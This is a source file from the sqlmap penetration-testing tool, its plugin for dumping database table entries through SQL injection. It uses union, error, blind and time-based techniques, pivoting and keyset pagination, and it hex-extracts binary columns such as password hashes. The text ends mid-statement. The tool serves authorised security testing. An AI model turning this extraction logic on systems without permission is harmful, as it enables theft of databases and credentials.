#!/usr/bin/env python

"""
Copyright (c) 2006-2026 sqlmap developers (https://sqlmap.org)
See the file 'LICENSE' for copying permission
"""

import re

from lib.core.agent import agent
from lib.core.bigarray import BigArray
from lib.core.common import arrayizeValue
from lib.core.common import Backend
from lib.core.common import clearConsoleLine
from lib.core.common import decodeIdentificator
from lib.core.common import foldIdentificatorCase
from lib.core.common import getLimitRange
from lib.core.common import getSafeExString
from lib.core.common import isInferenceAvailable
from lib.core.common import isListLike
from lib.core.common import isNoneValue
from lib.core.common import isNumPosStrValue
from lib.core.common import isTechniqueAvailable
from lib.core.common import prioritySortColumns
from lib.core.common import readInput
from lib.core.common import safeSQLIdentificatorNaming
from lib.core.common import singleTimeLogMessage
from lib.core.common import singleTimeWarnMessage
from lib.core.common import unArrayizeValue
from lib.core.common import unsafeSQLIdentificatorNaming
from lib.core.compat import xrange
from lib.core.convert import getConsoleLength
from lib.core.convert import getUnicode
from lib.core.data import conf
from lib.core.data import kb
from lib.core.data import logger
from lib.core.data import queries
from lib.core.dicts import DUMP_REPLACEMENTS
from lib.core.enums import CHARSET_TYPE
from lib.core.enums import DBMS
from lib.core.enums import EXPECTED
from lib.core.enums import PAYLOAD
from lib.core.exception import SqlmapConnectionException
from lib.core.exception import SqlmapMissingMandatoryOptionException
from lib.core.exception import SqlmapNoneDataException
from lib.core.exception import SqlmapUnsupportedFeatureException
from lib.core.settings import BINARY_FIELDS_TYPE_REGEX
from lib.core.settings import MYSQL_BINARY_CAST_TYPE_REGEX
from lib.core.settings import CHECK_ZERO_COLUMNS_THRESHOLD
from lib.core.settings import CURRENT_DB
from lib.core.settings import KEYSET_MIN_ROWS
from lib.core.settings import METADB_SUFFIX
from lib.core.settings import PLUS_ONE_DBMSES
from lib.request import inject
from lib.utils.hash import attackDumpedTable
from lib.utils.keysetdump import keysetDumpTable
from lib.utils.keysetdump import resolveKeysetCursor
from lib.utils.pivotdumptable import pivotDumpTable
from thirdparty import six
from thirdparty.six.moves import zip as _zip

def _chosenNames(choice, available, isTable=False):
    """
    Returns name(s) chosen by user, where those not being (exactly) one of available are considered as typed without paying attention to the letter case
    """

    retVal = []

    for name in choice.split(','):
        name = name.strip()
        exact = safeSQLIdentificatorNaming(name, isTable)
        retVal.append(exact if exact in available else safeSQLIdentificatorNaming(foldIdentificatorCase(name), isTable))

    return retVal

class Entries(object):
    """
    This class defines entries' enumeration functionalities for plugins.
    """

    def __init__(self):
        pass

    def dumpTable(self, foundData=None):
        self.forceDbmsEnum()

        if conf.db is None or conf.db == CURRENT_DB:
            if conf.db is None:
                warnMsg = "missing database parameter. sqlmap is going "
                warnMsg += "to use the current database to enumerate "
                warnMsg += "table(s) entries"
                logger.warning(warnMsg)

            conf.db = self.getCurrentDb()

        elif conf.db is not None:
            if ',' in conf.db:
                errMsg = "only one database name is allowed when enumerating "
                errMsg += "the tables' entries"
                raise SqlmapMissingMandatoryOptionException(errMsg)

            if conf.exclude and re.search(conf.exclude, conf.db, re.I) is not None:
                infoMsg = "skipping database '%s'" % unsafeSQLIdentificatorNaming(conf.db)
                singleTimeLogMessage(infoMsg)
                return

        conf.db = safeSQLIdentificatorNaming(conf.db) or ""

        if conf.tbl:
            tblList = conf.tbl.split(',')
        else:
            self.getTables()

            if len(kb.data.cachedTables) > 0:
                tblList = list(six.itervalues(kb.data.cachedTables))

                if tblList and isListLike(tblList[0]):
                    tblList = tblList[0]
            elif conf.db and not conf.search:
                errMsg = "unable to retrieve the tables "
                errMsg += "in database '%s'" % unsafeSQLIdentificatorNaming(conf.db)
                raise SqlmapNoneDataException(errMsg)
            else:
                return

        for tbl in tblList:
            tblList[tblList.index(tbl)] = safeSQLIdentificatorNaming(tbl, True)

        originalBinaryFields = conf.binaryFields
        binaryFields = [safeSQLIdentificatorNaming(foldIdentificatorCase(_)) for _ in originalBinaryFields or []]  # user-provided '--binary-fields' (auto-detected ones are added per-table)

        for tbl in tblList:
            if kb.dumpKeyboardInterrupt:
                break

            if conf.exclude and re.search(conf.exclude, unsafeSQLIdentificatorNaming(tbl), re.I) is not None:
                infoMsg = "skipping table '%s'" % unsafeSQLIdentificatorNaming(tbl)
                singleTimeLogMessage(infoMsg)
                continue

            conf.tbl = tbl
            kb.data.dumpedTable = {}

            if foundData is None:
                kb.data.cachedColumns = {}
                self.getColumns(onlyColNames=True, dumpMode=True)
            else:
                kb.data.cachedColumns = foundData

            try:
                if Backend.isDbms(DBMS.INFORMIX):
                    kb.dumpTable = "%s:%s" % (conf.db, tbl)
                elif Backend.isDbms(DBMS.SQLITE):
                    kb.dumpTable = tbl
                elif METADB_SUFFIX.upper() in conf.db.upper():
                    kb.dumpTable = tbl
                else:
                    kb.dumpTable = "%s.%s" % (conf.db, tbl)

                if safeSQLIdentificatorNaming(conf.db) not in kb.data.cachedColumns or safeSQLIdentificatorNaming(tbl, True) not in kb.data.cachedColumns[safeSQLIdentificatorNaming(conf.db)] or not kb.data.cachedColumns[safeSQLIdentificatorNaming(conf.db)][safeSQLIdentificatorNaming(tbl, True)]:
                    warnMsg = "unable to enumerate the columns for table '%s'" % unsafeSQLIdentificatorNaming(tbl)
                    if METADB_SUFFIX.upper() not in conf.db.upper():
                        warnMsg += " in database '%s'" % unsafeSQLIdentificatorNaming(conf.db)
                    warnMsg += ", skipping" if len(tblList) > 1 else ""
                    logger.warning(warnMsg)

                    continue

                columns = kb.data.cachedColumns[safeSQLIdentificatorNaming(conf.db)][safeSQLIdentificatorNaming(tbl, True)]
                colList = sorted(column for column in columns if column)

                if conf.exclude:
                    colList = [_ for _ in colList if re.search(conf.exclude, unsafeSQLIdentificatorNaming(_), re.I) is None]

                if not colList:
                    warnMsg = "skipping table '%s'" % unsafeSQLIdentificatorNaming(tbl)
                    if METADB_SUFFIX.upper() not in conf.db.upper():
                        warnMsg += " in database '%s'" % unsafeSQLIdentificatorNaming(conf.db)
                    warnMsg += " (no usable column names)"
                    logger.warning(warnMsg)
                    continue

                if Backend.isDbms(DBMS.MYSQL):
                    geometry = [_ for _ in colList if (columns.get(_) or "").upper() == "GEOMETRY"]
                    if geometry and not inject.checkBooleanExpression("ST_AsText(NULL) IS NULL"):   # Note: not available before MySQL 5.6
                        columns.update((_, "binary") for _ in geometry)

                colNames = ','.join(unsafeSQLIdentificatorNaming(column) for column in colList)
                rootQuery = queries[Backend.getIdentifiedDbms()].dump_table

                # Auto-treat binary-typed columns (blob/varbinary/bytea/image/raw) as '--binary-fields', so their
                # raw bytes (e.g. password hashes stored in binary form) are hex-extracted instead of being
                # silently truncated at a NUL / mangled by the text channel (issues #8, #582, #2827). The column
                # type is already known from the enumeration above, so this costs no extra request.
                # (PostgreSQL excluded: its bytea already renders as readable '\xHEX' through the default text
                # cast, and its hex path needs text input, so auto-hexing would double-encode.)
                # MySQL BIT/spatial store raw bytes the NCHAR text-cast NULLs (unlike MSSQL/PostgreSQL 'bit', which render fine), so hex them too
                autoBinary = [] if Backend.getIdentifiedDbms() in (DBMS.PGSQL, DBMS.INFORMIX) else [column for column in colList if columns.get(column) and (re.search(BINARY_FIELDS_TYPE_REGEX, getUnicode(columns[column])) or (Backend.isDbms(DBMS.MYSQL) and re.search(MYSQL_BINARY_CAST_TYPE_REGEX, getUnicode(columns[column]))))]
                conf.binaryFields = binaryFields + [_ for _ in autoBinary if _ not in binaryFields]
                if not conf.direct:
                    conf.binaryFields.extend(agent.preprocessField(tbl, _) for _ in autoBinary if agent.preprocessField(tbl, _) != _ and re.search(BINARY_FIELDS_TYPE_REGEX, getUnicode(columns[_])))  # e.g. MSSQL's image or Oracle's BLOB
                colString = ','.join(column if conf.direct and column in conf.binaryFields else agent.preprocessField(tbl, column) for column in colList)  # Note: direct() turns bare column names into their hex form
                longColumns = Backend.isDbms(DBMS.MAXDB) and any((columns.get(_) or "").startswith("LONG") for _ in colList)
                if Backend.isDbms(DBMS.ORACLE) and any("LOB" in (columns.get(_) or "") for _ in colList) or longColumns:
                    singleTimeWarnMessage("(longer) values of LOB columns will be trimmed because of the limitations of the back-end DBMS")
                if autoBinary:
                    debugMsg = "auto-treating binary column(s) '%s' as binary fields" % ', '.join(unsafeSQLIdentificatorNaming(_) for _ in autoBinary)
                    logger.debug(debugMsg)

                infoMsg = "fetching entries"
                if conf.col:
                    infoMsg += " of column(s) '%s'" % colNames
                infoMsg += " for table '%s'" % unsafeSQLIdentificatorNaming(tbl)
                if METADB_SUFFIX.upper() not in conf.db.upper():
                    infoMsg += " in database '%s'" % unsafeSQLIdentificatorNaming(conf.db)
                logger.info(infoMsg)

                entriesCount = 0

                def _dumpCountQuery():
                    if Backend.getIdentifiedDbms() in (DBMS.ORACLE, DBMS.DB2, DBMS.DERBY, DBMS.ALTIBASE, DBMS.MIMERSQL, DBMS.SNOWFLAKE, DBMS.MAXDB):
                        _ = rootQuery.blind.count % (tbl if not conf.db else ("%s.%s" % (conf.db, tbl)))
                    elif Backend.getIdentifiedDbms() in (DBMS.SQLITE, DBMS.ACCESS, DBMS.FIREBIRD, DBMS.MCKOI, DBMS.EXTREMEDB, DBMS.RAIMA):
                        _ = rootQuery.blind.count % tbl
                    elif Backend.getIdentifiedDbms() in (DBMS.SYBASE, DBMS.MSSQL):
                        _ = rootQuery.blind.count % ("%s.%s" % (conf.db, tbl)) if conf.db else tbl
                    elif Backend.isDbms(DBMS.INFORMIX):
                        _ = rootQuery.blind.count % (conf.db, tbl)
                    else:
                        _ = rootQuery.blind.count % (conf.db, tbl)
                    return agent.whereQuery(_)

                orderColumns = []

                def _orderColumns(index):
                    """
                    Returns column(s) for the ORDER BY clause of queries retrieving separate cells. Rows having the same value of a
                    (non-unique) column are being returned in an arbitrary order, which can differ between the queries for different
                    columns (e.g. usage of an index), thus silently mixing the data of different rows
                    """

                    if not orderColumns and Backend.isDbms(DBMS.SQLITE) and inject.checkBooleanExpression("(SELECT COUNT(*) FROM (%s) x)=1" % cellQuery(colList[0], index, "rowid")):
                        orderColumns.append("rowid")    # Note: not available in case of WITHOUT ROWID tables and views (3.36+)

                    if not orderColumns:
                        columns = prioritySortColumns(colList)
                        orderColumns.append(columns[0])

                        if len(columns) == 1 or not inject.checkBooleanExpression("(SELECT COUNT(DISTINCT %s) FROM %s)=(SELECT COUNT(*) FROM %s)" % (columns[0], kb.dumpTable, kb.dumpTable)):
                            _usable = lambda order: inject.checkBooleanExpression("(SELECT COUNT(*) FROM (%s) x)=1" % cellQuery(colList[0], index, order))

                            if _usable(','.join(columns)):
                                orderColumns[0] = ','.join(columns)
                            else:   # Note: columns of some types (e.g. LOB) can't be used for ordering, at least not in their original form, while there is also a limit on the sort key size
                                columns = [_ for _ in (next((_ for _ in (column, queries[Backend.getIdentifiedDbms()].cast.query % column) if _usable(_)), None) for column in columns) if _]

                                if columns:
                                    orderColumns[0] = columns[0]

                                while len(columns) > 1:
                                    if _usable(','.join(columns)):
                                        orderColumns[0] = ','.join(columns)
                                        break
                                    columns = columns[:len(columns) // 2]

                    return orderColumns[0]

                def cellQuery(column, index, order=None):
                    if order is None and not Backend.isDbms(DBMS.ORACLE):
                        order = _orderColumns(index)

                    if Backend.getIdentifiedDbms() in (DBMS.MYSQL, DBMS.PGSQL, DBMS.HSQLDB, DBMS.H2, DBMS.VERTICA, DBMS.PRESTO, DBMS.CRATEDB, DBMS.CACHE, DBMS.CLICKHOUSE, DBMS.SNOWFLAKE, DBMS.SPANNER):
                        query = rootQuery.blind.query % (agent.preprocessField(tbl, column), conf.db, conf.tbl, order, index)
                    elif Backend.getIdentifiedDbms() in (DBMS.HANA, DBMS.CUBRID):
                        query = rootQuery.blind.query % (agent.preprocessField(tbl, column), conf.db, tbl, order, index)
                    elif Backend.isDbms(DBMS.MONETDB):
                        query = rootQuery.blind.query % (agent.preprocessField(tbl, column), order, conf.db, tbl, index)
                    elif Backend.isDbms(DBMS.DB2):
                        table = tbl if not conf.db else ("%s.%s" % (conf.db, tbl))
                        query = rootQuery.blind.query % (agent.preprocessField(tbl, column), order, table, table, index)
                    elif Backend.isDbms(DBMS.ORACLE):
                        query = rootQuery.blind.query % (agent.preprocessField(tbl, column), tbl if not conf.db else ("%s.%s" % (conf.db, tbl)), index)
                    elif Backend.getIdentifiedDbms() in (DBMS.MIMERSQL, DBMS.DERBY, DBMS.ALTIBASE):
                        query = rootQuery.blind.query % (agent.preprocessField(tbl, column), tbl if not conf.db else ("%s.%s" % (conf.db, tbl)), order, index)
                    elif Backend.isDbms(DBMS.MSSQL):
                        query = rootQuery.blind.query3 % (agent.preprocessField(tbl, column), column, order, "%s.%s" % (conf.db, tbl) if conf.db else tbl, index)
                    elif Backend.getIdentifiedDbms() in (DBMS.SQLITE, DBMS.EXTREMEDB):
                        query = rootQuery.blind.query % (agent.preprocessField(tbl, column), tbl, order, index)
                    elif Backend.isDbms(DBMS.FIREBIRD):
                        query = rootQuery.blind.query % (index, agent.preprocessField(tbl, column), tbl, order)
                    elif Backend.getIdentifiedDbms() in (DBMS.INFORMIX, DBMS.VIRTUOSO, DBMS.FRONTBASE):
                        query = rootQuery.blind.query % (index, agent.preprocessField(tbl, column), conf.db, tbl, order)
                    else:
                        query = rootQuery.blind.query % (agent.preprocessField(tbl, column), conf.db, tbl, index)

                    return agent.whereQuery(query)

                # Keyset (seek) pagination for the error/query (inband) path too, not just the blind path below.
                # It fetches every cell value-anchored (MAX(col) WHERE key=K_r on a unique integer key), so the
                # per-cell retrievals of one row are pinned to the SAME physical row regardless of scan order,
                # threads or MVCC - unlike ORDER BY ... LIMIT/OFFSET, which silently misaligns cells once a
                # stable order is unavailable. UNION is intrinsically aligned (whole-row), so it is never preempted.
                count = None
                keysetDone = False
                if not conf.direct and not conf.noKeyset and not isTechniqueAvailable(PAYLOAD.TECHNIQUE.UNION) \
                        and any(isTechniqueAvailable(_) for _ in (PAYLOAD.TECHNIQUE.ERROR, PAYLOAD.TECHNIQUE.QUERY)):
                    count = inject.getValue(_dumpCountQuery(), expected=EXPECTED.INT, charsetType=CHARSET_TYPE.DIGITS)
                    if isNumPosStrValue(count) and (conf.keyset or int(count) >= KEYSET_MIN_ROWS):
                        keysetCursor = resolveKeysetCursor(tbl, colList)
                        if keysetCursor:
                            infoMsg = "using keyset (seek) pagination on column(s) '%s' " % ', '.join(keysetCursor)
                            infoMsg += "for table '%s'" % unsafeSQLIdentificatorNaming(tbl)
                            logger.info(infoMsg)

                            try:
                                # None when the walk gave up mid-table: nothing is kept, so the
                                # standard dump below redoes it rather than showing a short table
                                result = keysetDumpTable(tbl, colList, int(count), keysetCursor)

                                if result is not None:
                                    entries, lengths = result
                                    for column, columnEntries in entries.items():
                                        length = max(lengths[column], getConsoleLength(decodeIdentificator(column)))
                                        kb.data.dumpedTable[column] = {"length": length, "values": columnEntries}
                                        entriesCount = len(columnEntries)
                                    keysetDone = bool(kb.data.dumpedTable)
                            except KeyboardInterrupt:
                                kb.dumpKeyboardInterrupt = True
                                clearConsoleLine()
                                warnMsg = "Ctrl+C detected in dumping phase"
                                logger.warning(warnMsg)

                if not keysetDone and (any(isTechniqueAvailable(_) for _ in (PAYLOAD.TECHNIQUE.UNION, PAYLOAD.TECHNIQUE.ERROR, PAYLOAD.TECHNIQUE.QUERY)) or conf.direct):
                    entries = []
                    query = None

                    if Backend.getIdentifiedDbms() in (DBMS.ORACLE, DBMS.DB2, DBMS.DERBY, DBMS.ALTIBASE, DBMS.MIMERSQL, DBMS.SNOWFLAKE, DBMS.MAXDB):
                        query = rootQuery.inband.query % (colString, tbl if not conf.db else ("%s.%s" % (conf.db, tbl)))
                    elif Backend.getIdentifiedDbms() in (DBMS.SQLITE, DBMS.ACCESS, DBMS.FIREBIRD, DBMS.MCKOI, DBMS.EXTREMEDB, DBMS.RAIMA, DBMS.SNOWFLAKE):
                        query = rootQuery.inband.query % (colString, tbl)
                    elif Backend.getIdentifiedDbms() in (DBMS.SYBASE, DBMS.MSSQL):
                        # Partial inband and error
                        if not conf.direct and not (isTechniqueAvailable(PAYLOAD.TECHNIQUE.UNION) and kb.injection.data[PAYLOAD.TECHNIQUE.UNION].where == PAYLOAD.WHERE.ORIGINAL and not (Backend.isDbms(DBMS.SYBASE) and (conf.limitStart or conf.limitStop))):
                            table = "%s.%s" % (conf.db, tbl) if conf.db else tbl

                            if Backend.isDbms(DBMS.MSSQL) and not conf.forcePivoting:
                                warnMsg = "in case of table dumping problems (e.g. column entry order) "
                                warnMsg += "you are advised to rerun with '--force-pivoting'"
                                singleTimeWarnMessage(warnMsg)

                                query = rootQuery.blind.count % table
                                query = agent.whereQuery(query)

                                count = inject.getValue(query, blind=False, time=False, expected=EXPECTED.INT, charsetType=CHARSET_TYPE.DIGITS)
                                if isNumPosStrValue(count):
                                    try:
                                        indexRange = getLimitRange(count, plusOne=True)

                                        for index in indexRange:
                                            row = []
                                            for column in colList:
                                                query = cellQuery(column, index)
                                                value = inject.getValue(query, blind=False, time=False, dump=True) or ""
                                                row.append(value)

                                            if not entries and isNoneValue(row):
                                                break

                                            entries.append(row)

                                    except KeyboardInterrupt:
                                        kb.dumpKeyboardInterrupt = True
                                        clearConsoleLine()
                                        warnMsg = "Ctrl+C detected in dumping phase"
                                        logger.warning(warnMsg)

                            query = None    # Note: otherwise, (e.g.) number of entries is being used as a content of an empty table

                            if isNoneValue(entries) and not kb.dumpKeyboardInterrupt:
                                try:
                                    retVal = pivotDumpTable(table, colList, blind=False)
                                except KeyboardInterrupt:
                                    retVal = None
                                    kb.dumpKeyboardInterrupt = True
                                    clearConsoleLine()
                                    warnMsg = "Ctrl+C detected in dumping phase"
                                    logger.warning(warnMsg)

                                if retVal:
                                    entries, _ = retVal
                                    entries = BigArray(_zip(*[entries[colName] for colName in colList]))
                        else:
                            query = rootQuery.inband.query % (colString, conf.db, tbl)
                    elif Backend.getIdentifiedDbms() in (DBMS.MYSQL, DBMS.PGSQL, DBMS.HSQLDB, DBMS.H2, DBMS.VERTICA, DBMS.PRESTO, DBMS.CRATEDB, DBMS.CACHE, DBMS.VIRTUOSO, DBMS.CLICKHOUSE, DBMS.SPANNER):
                        query = rootQuery.inband.query % (colString, conf.db, tbl, prioritySortColumns(colList)[0] if conf.direct or isTechniqueAvailable(PAYLOAD.TECHNIQUE.UNION) else _orderColumns(int(count) - 1 if isNumPosStrValue(count) else 0))
                    elif Backend.isDbms(DBMS.HANA) and not conf.direct and not isTechniqueAvailable(PAYLOAD.TECHNIQUE.UNION):
                        query = "%s ORDER BY %s" % (rootQuery.inband.query % (colString, conf.db, tbl), _orderColumns(int(count) - 1 if isNumPosStrValue(count) else 0))   # Note: columns are being retrieved separately
                    else:
                        query = rootQuery.inband.query % (colString, conf.db, tbl)

                    query = agent.whereQuery(query)

                    if longColumns and isTechniqueAvailable(PAYLOAD.TECHNIQUE.UNION):   # Note: concatenation with values of other columns results with a garbage
                        query = None

                    if not entries and query and not kb.dumpKeyboardInterrupt:
                        try:
                            entries = inject.getValue(query, blind=False, time=False, dump=True)

                            if conf.direct and not isNoneValue(entries):  # Note: in all other cases '--start' / '--stop' are being handled by the (injection) techniques
                                entries = arrayizeValue(entries)
                                entries = [entries[_] for _ in getLimitRange(len(entries))]
                        except KeyboardInterrupt:
                            entries = None
                            kb.dumpKeyboardInterrupt = True
                            clearConsoleLine()
                            warnMsg = "Ctrl+C detected in dumping phase"
                            logger.warning(warnMsg)

                    # Note: width of the whole row is limited on SAP MaxDB, while LONG columns can't be retrieved in a blind manner
                    if isNoneValue(entries) and Backend.isDbms(DBMS.MAXDB) and isTechniqueAvailable(PAYLOAD.TECHNIQUE.UNION) and not kb.dumpKeyboardInterrupt:
                        try:
                            retVal = pivotDumpTable("%s.%s" % (conf.db, tbl) if conf.db else tbl, colList, blind=False)
                        except KeyboardInterrupt:
                            retVal = None
                            kb.dumpKeyboardInterrupt = True
                            clearConsoleLine()
                            warnMsg = "Ctrl+C detected in dumping phase"
                            logger.warning(warnMsg)

                        if retVal:
                            entries = BigArray(_zip(*[retVal[0][colName] for colName in colList]))

                    if not isNoneValue(entries):
                        if isinstance(entries, six.string_types):
                            entries = [entries]
                        elif not isListLike(entries):
                            entries = []

                        entriesCount = len(entries)

                        for index, column in enumerate(colList):
                            if column not in kb.data.dumpedTable:
                                kb.data.dumpedTable[column] = {"length": len(decodeIdentificator(column)), "values": BigArray()}

                            for entry in entries:
                                # skip a missing/empty ROW container, but NOT an empty-string CELL value
                                # (single-column dumps yield bare strings; len("")==0 must not drop the row)
                                if entry is None or (isListLike(entry) and len(entry) == 0):
                                    continue

                                if isinstance(entry, six.string_types):
                                    colEntry = entry
                                else:
                                    colEntry = unArrayizeValue(entry[index]) if index < len(entry) else u''

                                maxLen = max(getConsoleLength(decodeIdentificator(column)), getConsoleLength(DUMP_REPLACEMENTS.get(getUnicode(colEntry), getUnicode(colEntry))))

                                if maxLen > kb.data.dumpedTable[column]["length"]:
                                    kb.data.dumpedTable[column]["length"] = maxLen

                                kb.data.dumpedTable[column]["values"].append(colEntry)

                if not kb.data.dumpedTable and isInferenceAvailable() and not conf.direct:
                    infoMsg = "fetching number of "
                    if conf.col:
                        infoMsg += "column(s) '%s' " % colNames
                    infoMsg += "entries for table '%s' " % unsafeSQLIdentificatorNaming(tbl)
                    infoMsg += "in database '%s'" % unsafeSQLIdentificatorNaming(conf.db)
                    logger.info(infoMsg)

                    if Backend.getIdentifiedDbms() in (DBMS.ORACLE, DBMS.DB2, DBMS.DERBY, DBMS.ALTIBASE, DBMS.MIMERSQL, DBMS.SNOWFLAKE, DBMS.MAXDB):
                        query = rootQuery.blind.count % (tbl if not conf.db else ("%s.%s" % (conf.db, tbl)))
                    elif Backend.getIdentifiedDbms() in (DBMS.SQLITE, DBMS.ACCESS, DBMS.FIREBIRD, DBMS.MCKOI, DBMS.EXTREMEDB, DBMS.RAIMA):
                        query = rootQuery.blind.count % tbl
                    elif Backend.getIdentifiedDbms() in (DBMS.SYBASE, DBMS.MSSQL):
                        query = rootQuery.blind.count % ("%s.%s" % (conf.db, tbl)) if conf.db else tbl
                    elif Backend.isDbms(DBMS.INFORMIX):
                        query = rootQuery.blind.count % (conf.db, tbl)
                    else:
                        query = rootQuery.blind.count % (conf.db, tbl)

                    query = agent.whereQuery(query)

                    count = inject.getValue(query, union=False, error=False, expected=EXPECTED.INT, charsetType=CHARSET_TYPE.DIGITS)

                    # keyset (seek) pagination: forced with --keyset, automatic for large tables, off with --no-keyset
                    keysetCursor = resolveKeysetCursor(tbl, colList) if (not conf.noKeyset and isNumPosStrValue(count) and (conf.keyset or int(count) >= KEYSET_MIN_ROWS)) else None

                    lengths = {}
                    entries = {}

                    # Attempted before the chain below so that a walk which gave up mid-table (None) can
                    # fall through to the standard OFFSET paths - a short table is worse than a slow one.
                    # An interrupted walk keeps the chain out of a re-dump by claiming the branch itself.
                    keysetResult = None

                    if keysetCursor:
                        infoMsg = "using keyset (seek) pagination on column(s) '%s' " % ', '.join(keysetCursor)
                        infoMsg += "for table '%s'" % unsafeSQLIdentificatorNaming(tbl)
                        logger.info(infoMsg)

                        try:
                            keysetResult = keysetDumpTable(tbl, colList, count, keysetCursor)
                        except KeyboardInterrupt:
                            kb.dumpKeyboardInterrupt = True
                            clearConsoleLine()
                            warnMsg = "Ctrl+C detected in dumping phase"
                            logger.warning(warnMsg)

                            keysetResult = (entries, lengths)

                    if count == 0:
                        warnMsg = "table '%s' " % unsafeSQLIdentificatorNaming(tbl)
                        warnMsg += "in database '%s' " % unsafeSQLIdentificatorNaming(conf.db)
                        warnMsg += "appears to be empty"
                        logger.warning(warnMsg)

                        for column in colList:
                            lengths[column] = getConsoleLength(decodeIdentificator(column))
                            entries[column] = []

                    elif not isNumPosStrValue(count):
                        warnMsg = "unable to retrieve the number of "
                        if conf.col:
                            warnMsg += "column(s) '%s' " % colNames
                        warnMsg += "entries for table '%s' " % unsafeSQLIdentificatorNaming(tbl)
                        warnMsg += "in database '%s'" % unsafeSQLIdentificatorNaming(conf.db)
                        logger.warning(warnMsg)

                        continue

                    elif keysetResult is not None:
                        entries, lengths = keysetResult

                    elif Backend.getIdentifiedDbms() in (DBMS.ACCESS, DBMS.SYBASE, DBMS.MAXDB, DBMS.MSSQL, DBMS.MCKOI, DBMS.RAIMA):
                        if Backend.getIdentifiedDbms() in (DBMS.ACCESS, DBMS.MCKOI, DBMS.RAIMA):
                            table = tbl
                        elif Backend.getIdentifiedDbms() in (DBMS.SYBASE, DBMS.MSSQL, DBMS.MAXDB):
                            table = "%s.%s" % (conf.db, tbl) if conf.db else tbl

                        if longColumns:
                            warnMsg = "values of LONG columns can't be retrieved by using blind techniques"
                            singleTimeWarnMessage(warnMsg)

                        if Backend.isDbms(DBMS.MSSQL) and not conf.forcePivoting:
                            warnMsg = "in case of table dumping problems (e.g. column entry order) "
                            warnMsg += "you are advised to rerun with '--force-pivoting'"
                            singleTimeWarnMessage(warnMsg)

                            try:
                                indexRange = getLimitRange(count, plusOne=True)

                                for index in indexRange:
                                    for column in colList:
                                        query = cellQuery(column, index)

                                        value = inject.getValue(query, union=False, error=False, dump=True) or ""

                                        if column not in lengths:
                                            lengths[column] = 0

                                        if column not in entries:
                                            entries[column] = BigArray()

                                        lengths[column] = max(lengths[column], getConsoleLength(DUMP_REPLACEMENTS.get(getUnicode(value), getUnicode(value))))
                                        entries[column].append(value)

                            except KeyboardInterrupt:
                                kb.dumpKeyboardInterrupt = True
                                clearConsoleLine()
                                warnMsg = "Ctrl+C detected in dumping phase"
                                logger.warning(warnMsg)

                        if not entries and not kb.dumpKeyboardInterrupt:
                            try:
                                retVal = pivotDumpTable(table, colList, count, blind=True)
                            except KeyboardInterrupt:
                                retVal = None
                                kb.dumpKeyboardInterrupt = True
                                clearConsoleLine()
                                warnMsg = "Ctrl+C detected in dumping phase"
                                logger.warning(warnMsg)

                            if retVal:
                                entries, lengths = retVal

                    else:
                        emptyColumns = []
                        plusOne = Backend.getIdentifiedDbms() in PLUS_ONE_DBMSES
                        indexRange = getLimitRange(count, plusOne=plusOne)

                        if len(colList) < len(indexRange) > CHECK_ZERO_COLUMNS_THRESHOLD:
                            debugMsg = "checking for empty columns"
                            logger.debug(debugMsg)

                            for column in colList:
                                if not inject.checkBooleanExpression("(SELECT COUNT(%s) FROM %s)>0" % (column, kb.dumpTable)):
                                    emptyColumns.append(column)
                                    debugMsg = "column '%s' of table '%s' will not be " % (column, kb.dumpTable)
                                    debugMsg += "dumped as it appears to be empty"
                                    logger.debug(debugMsg)

                        if indexRange and not Backend.isDbms(DBMS.ORACLE):
                            _orderColumns(indexRange[-1])   # Note: must be done before starting the threads

                        try:
                            # Value-parallel dumping: one whole cell per worker, decoded sequentially, so there
                            # is NO per-cell LENGTH() probe (the position-parallel path needs one to split a
                            # value's characters across threads) and the per-column Huffman model + low-cardinality
                            # guessing engage under concurrency. Used for the boolean channel with '--threads', and
                            # for the HTTP/2 timeless oracle (its per-thread connections make concurrency safe and
                            # deterministic). Also used under '--eta' - including single-threaded time-based, the
                            # slowest channel - to drive one whole-job progress bar/ETA (how long the dump takes)
                            # instead of a per-cell counter. Eligibility (channel x threads/eta) is valueParallelEligible();
                            # '--dns-domain' keeps the classic loop (its OOB fast path bypasses bisection).
                            if not conf.dnsDomain and inject.valueParallelEligible():
                                # One value-parallel pass over every (non-empty) cell, so there is a single
                                # thread pool and values stream live as they complete - out of order, exactly
                                # like the error/union dumps - instead of a silent progress counter.
                                nonEmpty = [_ for _ in colList if _ not in emptyColumns]
                                tasks = [(column, index) for index in indexRange for column in nonEmpty]
                                retrieved = inject._threadedInferenceValues(lambda pair: cellQuery(pair[0], pair[1]), tasks, charsetType=None, dump=True) if tasks else []
                                retrieved = retrieved if retrieved is not None else [None] * len(tasks)
                                rows = [dict(zip(nonEmpty, retrieved[_ * len(nonEmpty):(_ + 1) * len(nonEmpty)])) for _ in xrange(len(indexRange))]

                                if kb.dumpKeyboardInterrupt:  # Note: only the complete rows
                                    rows = [row for row in rows if None not in row.values()]

                                for column in (colList if rows else ()):
                                    entries[column] = BigArray()
                                    lengths.setdefault(column, 0)

                                    for row in rows:
                                        value = row.get(column, " ")
                                        value = '' if value is None else value
                                        lengths[column] = max(lengths[column], getConsoleLength(DUMP_REPLACEMENTS.get(getUnicode(value), getUnicode(value))))
                                        entries[column].append(value)
                            else:
                                for index in indexRange:
                                    for column in colList:
                                        if column not in lengths:
                                            lengths[column] = 0

                                        if column not in entries:
                                            entries[column] = BigArray()

                                        value = " " if column in emptyColumns else inject.getValue(cellQuery(column, index), union=False, error=False, dump=True)
                                        value = '' if value is None else value

                                        lengths[column] = max(lengths[column], getConsoleLength(DUMP_REPLACEMENTS.get(getUnicode(value), getUnicode(value))))
                                        entries[column].append(value)

                        except KeyboardInterrupt:
                            kb.dumpKeyboardInterrupt = True
                            clearConsoleLine()
                            warnMsg = "Ctrl+C detected in dumping phase"
                            logger.warning(warnMsg)

                    for column, columnEntries in entries.items():
                        length = max(lengths[column], getConsoleLength(decodeIdentificator(column)))

                        kb.data.dumpedTable[column] = {"length": length, "values": columnEntries}

                        entriesCount = len(columnEntries)

                if len(kb.data.dumpedTable) == 0 or (entriesCount == 0 and kb.permissionFlag):
                    warnMsg = "unable to retrieve the entries "
                    if conf.col:
                        warnMsg += "of column(s) '%s' " % colNames
                    warnMsg += "for table '%s' " % unsafeSQLIdentificatorNaming(tbl)
                    warnMsg += "in database '%s'%s" % (unsafeSQLIdentificatorNaming(conf.db), " (permission denied)" if kb.permissionFlag else "")
                    logger.warning(warnMsg)
                else:
                    kb.data.dumpedTable["__infos__"] = {"count": entriesCount,
                                                        "table": safeSQLIdentificatorNaming(tbl, True),
                                                        "db": safeSQLIdentificatorNaming(conf.db)}

                    if not conf.disableHashing:
                        try:
